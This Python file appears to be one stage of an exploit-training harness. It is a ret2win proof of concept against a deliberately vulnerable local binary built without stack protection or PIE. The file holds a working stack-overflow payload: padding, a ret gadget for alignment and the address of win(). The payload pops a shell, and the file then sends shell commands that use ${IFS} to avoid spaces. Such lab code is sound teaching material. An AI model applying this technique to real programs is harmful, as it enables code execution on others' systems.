"""hello_win ("ret2win" バックドア関数パターン) に対する PoC（exploit_win.py の段階）。

対象: cc -fno-stack-protector -no-pie -O0 -g -o hello_win hello_win.c
      （カナリア無効・PIE 無効。win() のアドレスが固定で分かる前提）

プログラム中の win() はどこからも呼ばれないが、scanf("%s") のオーバーフローで
saved RIP を win に書き換えれば実行できる。win は目印 "PWNED_RET2WIN" を出して
から system("/bin/sh") を起動する。

注意: win → system("/bin/sh") は 16 バイトスタック整列(movaps)を要求するので、
saved RIP の手前に ret ガジェットを 1 つ挟んで整列を合わせる(古典的なやつ)。

学習・検証目的のみ。
"""
from .common import *

from . import marker as stage_marker




BIN = "hello_win"






def main():
    elf = ELF(binary(BIN), checksec=False)
    win = elf.sym["win"]
    ret = ROP(elf).find_gadget(["ret"])[0]      # 16B 整列用
    log.info("win = %#x, ret = %#x", win, ret)

    payload = flat_arch(b"A" * OFFSET, p64(ret), p64(win))
    assert not any(b in WS for b in payload), "win/ret に空白バイト"

    master_fd, slave_fd = pty.openpty()
    set_tty_canonical(slave_fd)   # ^D を EOF として使う（raw だと read が 0 を返さない）
    p = subprocess.Popen(argv(BIN), stdin=slave_fd, stdout=slave_fd, stderr=slave_fd, close_fds=True, start_new_session=True)
    # 親は slave を持たない。持ち続けると子が死んでも master に EOF/EIO が来ず、
    # read_for が自分のタイムアウトまで待ってしまう（実測: 子の死後 180 秒 blocked）。
    os.close(slave_fd)
    try:
        os.write(master_fd, payload)
        time.sleep(0.05)
        os.write(master_fd, b"\x04")    # payload を scanf に渡す
        time.sleep(0.05)
        read_for(master_fd, 0.15)
        os.write(master_fd, b"\x04")    # EOF → main ret → ret → win()
        time.sleep(0.15)
        os.write(master_fd, f"id;hostname;echo${{IFS}}{stage_marker(7)}${{IFS}}OK\n".encode())
        time.sleep(0.1)
        out = read_for(master_fd, 0.6, stop_on=b" OK\n")
    finally:
        reap(p)
        os.close(master_fd)

    body = out.decode(errors="replace")
    # "PWNED_RET2WIN" は win() （C 側）の出力なので台帳の外。段階の判定は台帳の marker で見る。
    ok = "PWNED_RET2WIN" in body and ("uid=" in body or f"{stage_marker(7)} OK" in body)
    log.success("ret2win 結果:\n%s", body.strip())
    log.success("win() 到達 & シェル: %s", ok)
    return ok


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    以前は main() が何も返さず、run() の「None は成功」で畳んでいたため、
    win() に届いていなくても PASS していた。いまは main() が bool を返す。
    """
    return bool(main())
